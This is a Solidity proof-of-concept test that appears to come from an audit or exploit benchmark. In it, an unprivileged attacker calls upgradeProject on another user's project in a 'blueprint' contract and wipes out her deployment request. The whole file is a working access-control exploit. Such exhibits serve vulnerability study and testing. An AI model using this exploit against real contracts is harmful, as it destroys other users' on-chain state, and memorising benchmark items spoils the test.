// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_421_L11_r1 is ExhibitHarness {
    address internal alice = address(0xA11CE1);
    address internal bob = address(0xB0B);

    function _createProjectWithDeployment() internal returns (bytes32 pid) {
        pid = keccak256("exploit-upgrade-project");
        vm.prank(alice);
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes32 pid = _createProjectWithDeployment();

        (, , bytes32[] memory before) = blueprint.getProjectInfo(pid);
        assertEq(before.length, 1, "deployment request not created");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, , bytes32[] memory afterUpgrade) = blueprint.getProjectInfo(pid);
        assertEq(afterUpgrade.length, 0, "deployment request not nullified");
    }
}
